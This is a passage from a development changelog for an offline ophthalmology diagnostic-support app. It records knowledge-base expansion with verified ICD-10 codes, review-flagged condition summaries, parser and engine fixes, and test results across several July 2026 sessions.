vitreous amyloidosis, FEVR, retinoblastoma, ARN, CMV retinitis, chorioretinal
coloboma, ocular albinism, achromatopsia, Terson, serpiginous choroiditis, LCA,
uveal effusion, post-op choroidal effusion, multifocal choroiditis/panuveitis,
AZOOR, CAR, Eales, hypotony maculopathy). Every ICD-10 code validated real +
billable; every About summary qualitative + review-flagged.

Running totals: **ICD 99/197 coded; authored About 83** (was 31). Retina: 0
uncoded. 176/176 tests pass. Next domains: Cornea, Neuro-Ophthalmic, Surface.

---

## 2026-07-17 — Session 10e: Retina batches A+B — ICD codes + richer About (plan B)

Working domain-by-domain (founder chose plan B): each body-area gets both its
verified ICD-10 codes AND richer hand-written About summaries before moving on.

**Retina batch A — 13 conditions** (Diabetic Macular Edema, Proliferative
Diabetic Retinopathy, Retinal Artery Macroaneurysm, Valsalva Retinopathy, chronic
CSCR, Myopic Macular Degeneration, Stargardt, Best, Cone Dystrophy, Choroideremia,
Degenerative Retinoschisis, Ocular Ischemic Syndrome, Commotio Retinae):
- ICD-10 codes added to ICD_MAP — all validated real + billable via the ICD-10
  tool; unspecified-eye default; NEEDS_CLINICAL_REVIEW + caution notes.
- Richer qualitative About summaries added to CONDITION_INFO (review:true).

**Retina batch B — 13 more** (Vitreomacular Traction, Solar Retinopathy,
Hemiretinal Vein Occlusion, Retinal Vasculitis, cicatricial ROP, Choroidal
Hemangioma, Gyrate Atrophy, Birdshot, Choroidal Rupture, Ocular Siderosis,
Malignant Hypertensive Retinopathy, Purtscher, Optic Pit Maculopathy) — same
treatment (validated ICD + richer About). Verified catches during lookup:
H44.319 is *chalcosis* (copper) not siderosis → used H44.329 (siderosis); H30.149
is APMPPE not birdshot → birdshot uses the posterior-inflammation bucket.

Running totals: **ICD 73/197 coded; authored About 57** (was 31). 176/176 tests pass.


---

## 2026-07-17 — Session 10d: KB-expansion standard — About + engine inputs required

**Founder ask:** "why only 31/334 have About content, what about the rest? And
make upcoming KB expansions include the About content along with engine inputs."

**Clarification of state:** all **334** conditions already have About content — 31
hand-authored rich summaries + **303 auto-derived** from each condition's own
definition; **zero are blank**. The "31" are simply the ones with the richer
written prose. (Also surfaced a real backlog: **197 conditions still lack an
ICD-10 code** — to be filled with *verified* codes over time, never fabricated.)

**Standard, now enforced:**
1. **`docs/KB_AUTHORING_CHECKLIST.md`** — the definition-of-done for every new
   condition: it must ship **engine inputs** (reachable `req` token, rule-out
   power, surfaces on its own evidence, no cross-conflict, review-flagged, ICD
   when verifiable) **and** **About content** (auto-derived from those same
   tokens, or a hand-authored entry for common conditions).
2. **New `kb-expansion` gate test** — "every expansion condition ships About
   content tied to its engine inputs": each new condition must resolve to About
   content, and a derived profile must surface the condition's own required
   token — proving the About text is generated from the engine inputs, keeping
   the two in lock-step as the KB grows.
3. **`ARCHITECTURE.md`** now points at the checklist from the KB section.

176/176 tests pass.

---

## 2026-07-17 — Session 10c: full "About" coverage + engine-connected info

**Founder ask:** "the About toggle needs fulfillment — more than 50% of the
conditions have no information. Also, try connecting that information to the
engine."

1. **100% coverage without fabrication (derived profiles).** Hand-writing prose
   for 300+ conditions would be slow and fabrication-prone. Instead the toggle
   now falls back to a **profile derived from each condition's OWN definition**
   already in the KB — its domain, ICD-10 code/label, and the required /
   supportive / contradicting findings the deterministic engine scores on,
   prettified into plain phrases. This is a faithful restatement of existing
   data, not invented content, so **every one of the 334 conditions now shows
   real information**. The 31 curated conditions still show their richer written
   summary; the rest show the derived profile, labelled *"auto-generated from
   this condition's definition"* (and flagging when the ICD code itself is
   pending review). New helpers: `buildConditionProfile`, `resolveConditionInfo`.
2. **Connected to the engine — "In this patient".** Each About card now appends a
   live block built from the engine's own evidence trail for that differential:
   which of the condition's findings are **observed** (matched), which are
   **missing** (would support), which **argue against** it — plus the current
   probability. So the reference card explains the engine's ranking for the
   actual exam in front of the clinician. **Guardrail preserved:** this is
   engine→display only; reference prose still never feeds scoring, and diagnosis
   stays deterministic. Because the derived profile is generated from the very
   tokens the engine reads, the definition-level content and the engine can never
   drift apart.
3. **Tests (condition-info now 9 cases):** assert every KB condition resolves to
   non-empty content, that the curated set stays "authored" and the rest are
   "derived", that a derived profile faithfully surfaces the condition's own
   required token, and that no quantitative figure is fabricated in either path.
   175/175 tests pass; app boots clean; red-flag alerts intact.

---

## 2026-07-17 — Session 10b: reference-library / living-research plan (explore only)

**Founder ask:** "Explore a plan of adding UI/UX optimised for acting like a
reference textbook, regularly updating research and studies, articles etc."

Wrote **`docs/REFERENCE_LIBRARY_PLAN.md`** — a proposal (nothing built). Core
idea: separate **curation** (central, periodic, source-linked, founder-reviewed)
from **use** (offline, in-app), so "living research" never becomes a runtime
network/PII dependency. The Session-10 ⓘ toggle is the UI shell it fills. Every
reference item must carry a real citation (PMID+DOI / named guideline); any LLM
use is *extractive summary of a fetched source*, labelled + provisional; content
is display-only and never re-enters scoring. Phased so Phases 1–2 (real cited
packs + offline viewer) cost **nothing new**; automated refresh (Phase 3) and
on-demand lookup (Phase 4) are founder-gated spend. Verified the research tooling
returns real citable material (PubMed). **Four decisions escalated to the founder**
(spend appetite, which guideline bodies to trust, scope/depth, whether to include
an online lookup). Awaiting his call before any build.

---

## 2026-07-17 — Session 10: "About this condition" reference toggle

**Founder ask:** "final suggestion diagnosis have a toggle button to provide a
brief paragraph of the scientific condition and other important facts the
clinician would find useful if required."

1. **New `ⓘ About this condition` disclosure** on the leading impression and on
   every ranked differential. Tapping it expands a plain-language summary +
   a few key clinical facts for that condition, then collapses again.
2. **Kept safe by design (no-fabrication guardrail):**
   - Reference prose lives in a **separate module** (`knowledge/condition-info.js`),
     deliberately OUTSIDE the diagnostic KB, so it can **never** influence the
     engine — scoring/routing/alerts still read only the structured req/sup/con
     tokens.
   - Content is intentionally **qualitative** — no invented statistics,
     likelihood ratios, numeric thresholds, drug doses, ICD codes, or citations.
     Just what the condition is, how it typically presents, and why it matters.
   - Every entry is **flagged provisional** and renders a visible *"pending
     clinician verification"* badge until the founder verifies it.
   - Conditions **without** an entry show a neutral *"no verified summary yet —
     add one in the KB editor"* state. Nothing is ever generated on the fly.
3. **Seeded ~31 common conditions** (uveitis, the cataract types, POAG/angle
   closure, dry eye/MGD, the conjunctivitides, blepharitis, diabetic retinopathy,
   dry/wet AMD, PVD/retinal tear/detachment, CRAO/CRVO, optic neuritis, corneal
   abrasion/microbial keratitis, keratoconus, scleritis/episcleritis, etc.).
   **All are `NEEDS_CLINICAL_REVIEW`** — please skim and correct any wording;
   I'll flip each to verified as you confirm it.
4. **New integrity tests** (`condition-info`, 5 cases): every key matches a real
   condition name, every entry is well-formed, all are flagged provisional, and
   a guard rejects any numeric/statistic/ratio/dose figure sneaking into the
   prose. 171/171 tests pass.

---

## 2026-07-16 — Session 9b: negation-safe free-text parsing (junk-finding fix)

**Caught during verification of Session 9.** The new free-text tokenizer read
the *default* fundus placeholder `"Flat, no breaks"` as a positive **retinal
break** — so **every blank/normal exam** silently carried a `retinal_break`
token (a would-be urgent finding fabricated from nothing). Root cause: naive
substring matching ignores negation.

- `slParseText` is now **negation-aware** (`slNegatedAt`): a keyword only emits
  a token if it isn't negated earlier in its clause. "no breaks", "without
  exudates", "denies floaters", "free of NVE" no longer fire; negation carries
  across "and" ("no exudates and hemorrhage" → neither) but an adversative
  "but"/"however" or a clause break resets it ("no injection but exudates
  present" → exudates). Real findings ("superior horseshoe tear") still fire.
- New guard test asserts a blank visit and the default placeholders emit **zero**
  tokens, that adjective-separated and "and"-joined negations are suppressed, and
  that a genuine positive still fires. 166/166 tests pass; cross-conflict at
  baseline.

**Why it matters:** this is exactly the "junk diagnosis" class the founder
flagged — a fabricated finding on a normal eye. It is now impossible via the
free-text path.

*Verification note for the founder:* an **isolated** sign entered as free text
only surfaces a condition when the knowledge base has a condition that
*requires* that sign (e.g. LOCS grades → cataract works, because a high grade
also implies gradual blur; gonio narrow angle → angle conditions work). A
free-text "retinal tear" with no symptoms currently surfaces nothing because no
KB condition lists `retinal_break` as a required finding — a **KB content gap**,
not an engine fault, and a candidate for a future batch (a dedicated "Retinal
Break / Tear" entry, clinically reviewed).

---

## 2026-07-16 — Session 9: structured exam fields now drive the engine live

**Founder ask:** "more than 50% of clickable options in the slit lamp and other
pages don't even do anything on clicking, and no output is fed to the engine."

**Root cause:** the engine only read the *chip-list* findings
(`V.sl.findings`/`V.fun.findings` via `FINDING_TOKEN_MAP`). It never read the
**structured per-eye fields** — the AC cells/flare dropdowns, the LOCS lens
grades (NS/C/PSC), or the free-text cornea/conjunctiva/lids/macula/vessels/
periphery/vitreous boxes, gonioscopy Shaffer grades, and motility notes. Those
were fully clickable/typeable but emitted **nothing**, so recording them changed
no differential.

1. **Engine reads every structured field (SOURCE 9b + fundus/motility/gonio).**
   Added `slGrade`/`slNum`/`slParseText` helpers and a keyword-map tokenizer so:
   - **AC cells/flare dropdowns** → `cells_present`/`flare_present` **plus the
     graded token** (`cells_2/3/4`, `flare_2/3/4`) that Session 8 wired into
     uveitis/endophthalmitis severity.
   - **LOCS grades** → `nuclear_sclerosis_grade_N` / `cortical_opacity` /
     `psc_opacity` (only at grade ≥2, so a normal lens stays silent).
   - **Free-text cornea/conj/lids/macula/vessels/periphery/vitreous** →
     keyword-parsed into signs (`corneal_edema`, `follicles`,
     `blepharitis_anterior`, `cotton_wool_spots`, `retinal_break`,
     `vitreous_hemorrhage`, drusen, etc.).
   - **Gonioscopy** Shaffer grade ≤1 → `narrow_angle`/`angle_closure_risk`;
     recess/rubeosis/pigment parsed. **Motility** notes → `limited_abduction`,
     `nystagmus_other_eye`, gaze deficits.
2. **Every previously-inert handler now re-runs the engine.** Wired
   `runDiagnosticEngine()`+`renderAdvisory()` into the slit-lamp
   (lids/conj/cornea/flare/cells), fundus (macula/vessels/periphery/vitreous)
   and gonioscopy/motility handlers so typing/selecting updates the live
   differential immediately.
3. **No false positives.** Normal values (`WNL`, `White and quiet`, `Clear`,
   grade 0) emit no sign tokens — asserted by a new guard test.
4. **New guard test** (`engine-structured-fields`, 6 cases) locks in that each
   structured field emits its expected token and that a normal exam stays
   silent. Token registry regenerated.

**Verified** — 165/165 unit tests (159 + 6 new); end-to-end, structured cells
3+/flare 2+ dropdowns alone now drive Anterior Uveitis (Acute) to 83%, LOCS
grades drive cataract, fundus vessel text drives diabetic signs, gonio grade 1
drives narrow-angle; cross-conflict at baseline.

---

## 2026-07-16 — Session 8: clickable-input integrity + linter guard + KB batch 9 + graded-severity engine refinement

**Founder ask:** flag findings with no clickable input; cross-check that every
clickable option feeds the engine live; keep expanding the KB and refining the
engine.

1. **Cross-checked every clickable → engine.** Audited all symptom chips and
   slit-lamp/fundus findings against engine consumption and fixed **8 dead-end
   clickables** that produced tokens no condition used: 2 chips
   (`fb_sensation`→`foreign_body_sensation`; removed the redundant
   `foreign_body_high_speed`) and 6 findings (IOL-in-bag/aphakia→`post_surgery`,
   small drusen→`age_related`, pavingstone/white-without-pressure→
   `peripheral_degeneration`, PPA alpha zone wired into POAG). Confirmed chip,
   slit-lamp and fundus toggles all re-run the engine live. New guard test
   (`kb-ui-reachability`) asserts every chip & finding emits a consumed token.
2. **KB Editor linter — "no clickable input".** `kbBuildContext` now computes a
   per-token `clickable` flag; the linter warns when an authored (incl. custom)
   condition needs a required finding that can only be typed as free-text,
   telling the founder to add a chip/finding. Info-level for sup/con.
3. **KB batch 9 — 17 conditions (334 total):** multifocal choroiditis, AZOOR,
   cancer-associated retinopathy, Eales, hypotony maculopathy, Susac, orbital
   rhabdomyosarcoma/lymphoma, Schwartz-Matsuo, gelatinous drop-like &
   spheroidal corneal degeneration, Stevens-Johnson (ocular), trachoma,
   ophthalmia neonatorum, conjunctival lymphoma, pyogenic granuloma,
   dacryolithiasis. Distinct required-token pairs; cross-conflict at baseline.
4. **Engine refinement — severity grading now counts.** Wired previously-unused
   graded tokens (`cells_2/3/4`, `flare_2/3/4`, `nuclear_sclerosis_grade_2/4`)
   into the conditions where severity matters, so recording e.g. 3+ cells/flare
   raises Anterior Uveitis confidence (76%→83%) and a 4+ reaction feeds
   endophthalmitis/hypopyon uveitis. Unused precise-token count dropped further.

**Verified** — 159/159 unit tests; click-audit clean; cross-conflict at
baseline; e2e-audit + linter/attachment/past-visit/WNL e2e pass.

---

## 2026-07-16 — Session 7: bug-fixes + WNL + file import + KB batch 8

**Founder-reported problems, all addressed:**

1. **KB page froze with no escape** — `.modal-box` had no max-height/overflow, so
   the 293-item list pushed Close off-screen. Bounded + scroll; reworked the KB
   modal into a searchable list where each condition shows "enter: <required
   findings>".
2. **"Conditions provide no input"** — the registry's reachability counts
   free-text producers, hiding that **5 conditions had no clickable path** to
   their required findings and ~25 tokens were click-orphans. Added them as
   searchable symptom chips / signs (new categories: Eye Movement & Neuro,
   Cornea & Surface Signs, History & Triggers). **Now 0 conditions are
   click-blocked**, enforced by a new guard test (kb-ui-reachability).
3. **Past visit showed only the diagnosis** — now a full read-only summary
   (complaint, history, VA/Rx, anterior seg + IOP + findings, posterior/neuro,
   assessment + plan).
4. **Hectic entry** — new header **"✓ Normal (WNL)"** button fills a section's
   normal values, marks it done, and feeds the engine; normal IOP now derives
   `normal_iop` and is wired as a soft contradictor to the IOP-elevated
   glaucomas, so marking IOP normal visibly lowers glaucoma likelihood.
5. **File import** — new js/ui-attach.js: attach PDFs/scans/images to
   Investigations (visit) and to the Patient Chart as "Documents & prior
   reports" (patient, across visits). Offline data-URL storage (~1.5 MB/file
   cap), view/remove, audit-logged.
6. **KB batch 8 — 24 conditions (317 total):** corneal dystrophies (PPCD,
   Schnyder, Meesmann, Macular, CHED), corneal hydrops, dellen, xerophthalmia,
   giant fornix, JIA/TINU/syphilitic uveitis, diabetic papillopathy, Foster
   Kennedy, tilted disc, Terson, serpiginous choroiditis, Leber congenital
   amaurosis, uveal/choroidal effusion, ghost-cell glaucoma, microspherophakia,
   blepharochalasis, eyelid capillary hemangioma. Distinct required-token pairs;
   cross-conflict audit held at baseline (one new benign dystrophy-mimic pair).

**Verified** — 158/158 unit tests; e2e for KB modal, past-visit, WNL, file
attachments, and the earlier flows all pass; cross-conflict at baseline.

---

## 2026-07-16 — Session 6: node-graph clarity + click-to-field, patient chart + audit, panel tabs, KB batch 7

**Founder requests, all delivered (presentation/data-layer only — no engine,
scoring, red-flag, or offline changes):**

1. **Clearer node-graph + click-to-field.** The inline live loop now tells a
   numbered story (① what you entered → ② most likely → ③ check next); the
   full-screen map got plain-language column headers and now bolds the LEADING
   candidate's evidence edges while rivals fade (no more hairball). A "check
   next" suggestion navigates to the step AND drops a hint banner naming the
   exact finding, expands the finding sections, and pre-searches it — you land
   on the control, not just the page.
2. **Patient chart + multi-visit follow-up + audit trail.** Opening a patient
   now lands on a chart: previous visit summarised first, full visit timeline,
   then continue/start-follow-up. A follow-up carries the patient's history
   (ocular/medical/family/social) forward automatically. New append-only audit
   log records who did what, when (created/opened/started/continued/viewed/
   completed/exported), shown on the chart.
3. **Advisory panel organised into tabs** — Alerts + Leading Impression always
   visible; Differentials | Check next | Reasoning as focused tabs. Removes the
   old everything-at-once stack and its duplication.
4. **KB batch 7 — 11 conditions (293 total):** retinoblastoma (urgent), ocular
   toxocariasis, acute retinal necrosis (urgent), CMV retinitis, primary
   congenital glaucoma, Peters anomaly, aniridia, optic nerve hypoplasia,
   chorioretinal coloboma, ocular albinism, achromatopsia — pediatric /
   leukocoria / necrotizing-retina gaps. Cross-conflict audit held at baseline.

**Verified** — 155/155 unit tests; multi-visit, click-to-field, tabs, widths,
loop, audit, and review e2e all pass; cross-conflict audit unchanged.

---

## 2026-07-15 — Session 5 (increment AD): live node-graph engine + always-reachable copilot

**Founder report:** "I don't see the AI diagnostic engine on the right anymore
— the live visual map / self-correcting loop." Two root causes found:

1. The glass-box reasoning map had been **collapsed behind a toggle**
   (`FLOWMAP_VISIBLE = false`) — the whole visual engine read as missing.
2. Deeper: the advisory panel is **`display:none` on screens ≤1000px**
   (`css/entopic.css`) — so on a tablet/narrow laptop (the chairside reality)
   the entire copilot vanished.

Both fixed; the engine view was also reworked into a live node-graph per the
founder's choice. **Presentation/layout only — no engine, scoring, red-flag, or
offline changes.**

**A — Live node-graph reasoning map** (`js/ui-flowmap.js`):
- Visible by default with a pulsing "Diagnostic Engine · live" header.
- **Inline live loop** (fits the 310px panel): INPUTS (token chips) → the
  leading match as a node with an SVG confidence ring + its supporting/
  contradicting evidence → close rivals → **CHECK NEXT** discriminators (from
  `V.nextTests`, clickable to the right exam step). Shows the loop at a glance.
- **Full-screen node-graph overlay** ("expand ⤢"): inputs → candidate
  conditions (sized/coloured by confidence, leader highlighted) with edges
  coloured green (supports) / red-dashed (contradicts) → check-next nodes,
  clickable. Inline SVG, no libraries (offline-first). Reachable at any width.
- The original 6-stage pipeline is preserved as a collapsible "Pipeline detail"
  for full provenance.

**B — Engine reachable on every screen size** (`index.html`, `css/entopic.css`,
`js/ui-flowmap.js`, `js/app.js`):
- Persistent header **"● Engine · NN%"** button with a live confidence badge
  (leading dx % + red-flag count), visible at all widths.
- ≤1000px no longer hides the panel — it becomes a **slide-over drawer** the
  button opens (dimmed backdrop; closes on navigation). On wide screens the
  button opens the full-screen map. The whole copilot is now one tap away
  chairside.

**Verified** — 155/155 unit tests; e2e at **1440/900/600px** (engine reachable,
node-graph renders, check-next navigates + re-runs engine, drawer opens/closes,
**red flags fire**); e2e-audit, loop, and review-flow all pass; no console
errors. (Rapid-capture / voice entry to reduce data-entry burden is planned as
a founder-gated follow-up.)

---

## 2026-07-15 — Session 5 (increment AC): founder review flow + expansion batch 6

**Founder review flow (verified end-to-end).** Verification found the review
contract existed only in file comments — provisional conditions had no runtime
flag, no way to be *found*, and no way to be *marked verified* (the compiler
re-stamps every save provisional). Completed it:

- `loader.js` stamps every expansion condition `review_status =
  NEEDS_CLINICAL_REVIEW` at runtime; local edits replay after the loader, so a
  recorded verification overrides the stamp.
- The KB editor now has a **Review Queue** — urgent entries first (their
  urgency flags are the riskiest thing to leave unreviewed) with a live count;
  clicking an entry opens it.
- New **"Mark clinically verified"** action records `VERIFIED_BY_CLINICIAN` +
  date on the live condition and persists it (local + cloud when owner is
  signed in). It deliberately bypasses the compiler; any later edit re-flags
  the condition provisional so changed content is always re-reviewed. A status
  line shows provisional / verified / curated state.
- Headless-browser e2e proves the whole loop: 133 provisional queued (36
  urgent first) → open → verify → persist across reload → re-flag on edit;
  engine + red flags intact.

**Expansion batch 6 — 12 more conditions** (each specific-req + real
contradictors, all surface #1–#2, no new cross-conflicts): molluscum (lid),
conjunctivochalasis, corneal dermoid, descemetocele, asteroid hyalosis,
vitreous amyloidosis, FEVR, phacolytic glaucoma, plateau iris syndrome, Duane
retraction, Brown syndrome, infantile nystagmus. **KB now 282 conditions.**

**Verified** — **155/155** tests; cross-conflict audit unchanged.

---

## 2026-07-15 — Session 5 (increment AA): diagnostic refinement loop — "what to check next"

**Founder ask:** since Entopic gives a ranked differential rather than a bare
probabilistic diagnosis, the UI should surface the most likely candidate by
ranking AND suggest the next test to run, looping to sharpen the diagnosis.

**What**

- **Leading Impression** headline in the advisory panel — states the top-RANKED
  candidate plainly (name, confidence word, %) with the un-negotiable
  "Advisory only — clinical correlation required. Not a definitive diagnosis."
  caveat right on it. Makes the ranking-based most-likely explicit without ever
  dressing it up as a probabilistic verdict.
- **Next-test recommender** (`computeNextTests`, new engine stage 12) — the
  refinement loop. When ≥2 candidates genuinely compete (within 0.30 of the
  leader), it finds the findings that best DISCRIMINATE them: confirm the
  leader, or rule out a close rival. Each suggestion shows what it supports /
  argues against and links to the exam step where it's recorded — clicking
  re-runs the engine (via existing `nav()`), so the list refines as the workup
  proceeds. Fully deterministic and inspectable; **no LLM, no probabilistic
  guessing in the diagnostic path.**
- **Trustworthy by construction:** only suggests findings that can actually be
  ENTERED (reachable tokens — a suggestion you can't act on is useless); stays
  quiet when one diagnosis already dominates; skips onset/course tokens
  (captured at intake); labels tokens from their canonical finding name only
  (no mislabeling a generic token as one specific sign).
- **"Narrow the Diagnosis"** section renders the suggestions as clickable rows.

**Verified** — 8 new dedicated tests (enterable-only, quiet-when-dominant,
fires-on-competition with a real discriminator, deterministic, valid targets,
loop-actually-refines) + full suite **153/153**; a headless-browser check
confirms the Leading Impression + Narrow-the-Diagnosis panels render and a
suggestion navigates and re-runs the engine. Offline path intact.

---

## 2026-07-15 — Session 5 (increment Z): cross-condition conflict audit — stop conditions "fighting" and producing junk differentials

**Founder ask:** "Cross check each condition and tokens — make sure all these
will work correctly and not fight/cross each other and produce a junk
diagnosis. If needed refine the logic."

**Audit built** — a new cross-condition conflict audit runs *every* condition's
own textbook presentation (its req + sup) through the real engine and reports:
(A) conditions BURIED — not in the top 3 of their own presentation; (B)
CROSS-DOMAIN JUNK — an unrelated, non-urgent condition from another domain
outscoring the target on its own presentation; (C) CONFUSABLE PAIRS — two
conditions the engine can't tell apart (near-identical req+sup). Baseline was
bad: **BURIED 14, CROSS-DOMAIN JUNK 5, plus one 100%-identical pair.**

**Two engine-logic refinements (the real fixes):**

1. **Absolute urgent priority → bounded urgent sort nudge.** The old sort gave
   *any* urgent condition scoring >0.2 absolute priority over every non-urgent
   one — so a 0.21 urgent floated above a 0.79 confident real match. That was
   the primary junk source. Replaced with a small additive sort bonus (+0.08,
   only once an urgent condition clears a 0.15 plausibility floor) so a strong
   non-urgent diagnosis stays on top while a genuinely-close urgent still wins
   near-ties. **Safety unchanged:** red-flag ALERTS are computed separately and
   remain un-suppressible regardless of list order.

2. **Gating now confers VISIBILITY, not inflated confidence.** Decision-tree
   gates (e.g. "pain + photophobia → consider anterior inflammation") were
   multiplying the gated conditions' scores by **1.3×**. That floated a
   partially-matched Anterior Uveitis (raw 0.68 → 0.88) above the better-matched
   keratitis on a corneal presentation, and overstated displayed confidence.
   Removed the boost: gated conditions are still force-surfaced for
   consideration (their gate reason bypasses the display floor, and urgent ones
   get the sort nudge) but their probability now reflects the ACTUAL evidence.

**Result:** BURIED **14 → 1**, CROSS-DOMAIN JUNK **5 → 2** — and every
remainder is a genuine clinical near-tie within 0.02–0.04 (e.g. an urgent shown
just above a 0.77 non-urgent, or Exposure Keratitis vs Exposure Keratopathy,
which are the same entity). No unrelated winners left.

**Latent test bug found & fixed:** the golden AACC vignette fed a non-existent
token `nausea_vomiting` (the real chip emits `vomiting`, js/data-model.js). The
engine silently ignored it; the test only passed because the now-removed gate
boost masked the missing match. Corrected the vignette to the real token — AACC
now clears >0.8 on genuine evidence, not on an artificial boost.

**Escalated to founder (clinical-modeling decision, not fabricated):** the one
100%-identical pair is **Microbial Keratitis ~ Corneal Ulcer** — clinically a
microbial keratitis *is* an infective corneal ulcer. Whether to merge them or
how to distinguish them (which name/ICD to keep) is a clinical call; the engine
already tie-breaks them deterministically, so they sit adjacent (both
"sight-threatening corneal ulcer") rather than flickering. Flagged for review.

**Verified** — full suite **142/142** (golden AACC-tops, flashes+floaters →
Retinal Tear, POAG-cannot-suppress-AACC, and the 3000-visit fuzz all still
hold; the fuzz well-formedness check was updated to mirror the new bounded sort
key). Diagnostic reasoning stays fully deterministic and offline.

**Then (same session): dedup + expansion batch 4.**

- **Removed an accidental duplicate.** "Thygeson Superficial Punctate
  Keratopathy" (expansion) and "Thygeson Superficial Punctate Keratitis"
  (curated) are the same disease — the name-dedup check missed it because only
  the last word differed. Folded the expansion version's richer findings into
  the canonical curated entry and deleted the duplicate. KB back to a clean
  count (no two entries for one entity here).
- **Added 10 high-yield conditions (batch 4), each with a SPECIFIC required
  token** so it surfaces cleanly and can't cross-fire into unrelated
  presentations: Vogt-Koyanagi-Harada, Behçet (ocular), Coats disease, Sickle
  cell retinopathy, Angioid streaks, Ocular histoplasmosis (POHS), MEWDS,
  Corneal graft rejection, Uveitis-Glaucoma-Hyphema (UGH) syndrome, and
  Carotid-cavernous fistula. Each carries a rich contradicting profile.
- **Confirmed no new junk:** the cross-conflict audit is UNCHANGED after the
  batch (buried 1, cross-domain junk 2 — all pre-existing benign near-ties); all
  10 new conditions rank #1–#2 on their own presentation (0.77–0.79), behind
  only genuine clinical neighbors. All remain **NEEDS_CLINICAL_REVIEW**, and
  their urgency flags in particular need founder sign-off.

**Verified again** — full suite **145/145** (adds the new cross-conflict guard);
both e2e browser audits pass.

**Then: dead-test-token remap + expansion batch 5.**

- **Remapped dead `tests` tokens to reachable equivalents.** Many `tests`
  entries were free-text labels with no input producer — unenterable, so they
  could never confirm a condition, earn test-share, or feed the new next-test
  loop. Remapped 74 usages (37 distinct) to their unambiguous reachable
  equivalents — pure synonym/typo fixes, no clinical-meaning change
  (`weiss_ring`→`pvd_weiss_ring`, `microaneurysm`→`microaneurysms`,
  `RAPD`→`RAPD_positive`, `corneal_infiltrate`→`stromal_infiltrate`, …).
  Deduped the resulting collisions and other pre-existing duplicate tokens.
  **Distinct dead test tokens 133 → 96**, capped by a new token-health guard.
- **Expansion batch 5 — 12 more conditions**, each with a specific required
  token + clinically-meaningful contradictors so they slot in without
  cross-firing: Posner-Schlossman, ICE syndrome, malignant glaucoma,
  neuroretinitis, papillophlebitis, Tolosa-Hunt, cavernous sinus thrombosis,
  chlamydial conjunctivitis, ocular cicatricial pemphigoid, toxic
  keratoconjunctivitis, APMPPE, and PIC. All rank #1–#2 on their own
  presentation (78–88%); cross-conflict audit unchanged. **KB now 270
  conditions.** All batch-5 entries are **NEEDS_CLINICAL_REVIEW** (urgency
  flags especially).

**Verified** — full suite **154/154**; both e2e browser audits pass.

---

## 2026-07-13 — Session 4 (increment Y): KB-wide richness — deep, integrated token profiles for every condition

**Founder standard:** every condition must carry a rich, fully-integrated set
of findings (supportive AND contradicting) — not a thin sketch — "the
diagnostic engine should be absolutely perfect." Baseline was poor: **0/249
conditions had ≥20 firing tokens, 200 were under 8, 191 had no contradicting
findings**, and the reachable vocabulary was only 279.

**What**

- **Vocabulary enabler** — wired all 172 selectable slit-lamp/fundus findings
  to emit their own canonical sign token (not just generic pain/blur), so every
  observable sign is a precise firing token. Reachable vocabulary **279 → 428**.
  This is the raw material for RELEVANT depth (vs padding).
- **Richness standard in the shared linter** (`js/kb-authoring.js`) — the
  editor now warns live when a condition has too few firing findings or no
  contradicting findings, and targets ~20 for a fully-integrated profile.
- **Enriched every remaining curated domain** as bounded rewrites — Glaucoma,
  Refractive, Binocular, Lens, Surface & Lids (on top of Retina/Neuro/Cornea
  from increment X). Refractive errors and benign lid/conjunctival lesions gain
  rich CONTRADICTING profiles (any pathology red-flag rules them out) — exactly
  the rule-out power the engine lacked.
- **Enriched all 112 provisional expansion conditions** — deeper supportive
  findings + real contradicting features per condition. No bulk padding: every
  added token is a genuine feature or genuine contra for that specific
  condition.
- **Folded the standard into the gate + guard** — the batch gate
  (`kb-expansion.test.js`) now REQUIRES new conditions to have contradicting
  findings and a non-thin profile; the token-health guard caps dead tokens
  (≤3), no-con conditions (≤20), thin (<8 firing, ≤50), and holds a KB mean
  firing floor (≥10). Caps ratchet down as enrichment continues.

**Result (whole KB):** dead sup/con tokens **79 → 1**; conditions with no
contradicting findings **191 → 17**; conditions under 8 firing tokens
**200 → 43** (the rest are focused urgent/trauma entries where fewer findings
is clinically appropriate); **mean firing tokens roughly doubled to ~11.3**,
with most conditions now in the 12–15 band.

**Verified** — full suite **142/142** (incl. the stress/fuzz suite —
red-flag un-suppressibility, determinism, KB-wide reachability all still hold
at the new richness) and both e2e browser audits pass. All enriched/authored
conditions remain **NEEDS_CLINICAL_REVIEW**.

**Honest status vs the ~20 target:** the KB is now dramatically richer and
almost entirely free of dead/irrelevant tokens, but the *mean* is ~11–13, not
20. Pushing every one of 249 to a literal 20 with only real, relevant tokens is
a continued, per-condition pass (and some focused conditions top out lower by
nature) — the standard is now enforced and measured so it keeps climbing
without regressing.

---

## 2026-07-13 — Session 4 (increment X): KB token-health cleanup (founder-flagged)

**Founder flagged** that a significant portion of conditions had no / very
limited / irrelevant tokens. An audit confirmed it: **58 "thin" conditions**
(≤3 total tokens) and **79 "dead" supportive/contradicting token usages** —
tokens that look like evidence but that *no exam input produces*, so they never
affect scoring (e.g. `metamorphopsia` instead of the real `distortion`,
`reduced_acuity` instead of `reduced_vision`, `IOP_elevated` instead of
`high_iop`, `nausea_vomiting` instead of `vomiting`, plus `painless`,
`asymptomatic`, …). Also **191/249 conditions had no contradicting token at
all**, limiting the engine's ability to rule diagnoses *out*.

**What**

- **Synonym remap** — replaced 35 dead sup/con/temporal tokens across the
  curated files with their correct reachable equivalents (a condition's stated
  evidence now actually fires).
- **Loader de-dupe** — token lists are de-duplicated on load, so remapping /
  editing can never create a duplicate that double-counts as evidence.
- **Enriched Retina (22), Neuro (16) and Cornea (25)** — bounded clean rewrites
  giving each condition a richer, DIFFERENTIATING profile: added reachable
  supportive tokens and, crucially, **contradicting tokens** (e.g. CRAO now
  `con: pain_severe`; Dry AMD `con: distortion` so a distortion-dominant
  picture favours Wet AMD; cranial-nerve palsies contradict each other's
  diplopia axis; keratitis entries `con: itching_dominant`). Dead tokens
  stripped. Required tokens unchanged so routing/behaviour and every golden
  vignette are preserved.
- **Wired real slit-lamp signs that produced nothing** — the "Ciliary flush",
  "Cells — n+", "Flare — n+", "Posterior/Anterior synechiae", "Fibrin"
  findings now emit their specific sign tokens (`ciliary_flush`,
  `cells_present`, `flare_present`, `synechiae`, `fibrin`), so the uveitis
  conditions' evidence finally fires. Anterior/Uveitis + Lens dead tokens then
  remapped to reachable equivalents.
- **`tests/kb-token-health.test.js` (new, 4 checks)** — makes token quality a
  permanent, measured standard: no dead REQUIRED token anywhere; dead sup/con
  usages capped (now **≤12**, was 79) and meant to keep trending down; thin
  conditions capped (now **≤32**, was 58); no stray no-required-token entries.

**Result:** thin conditions **58 → 30**; dead sup/con usages **79 → 10** (an
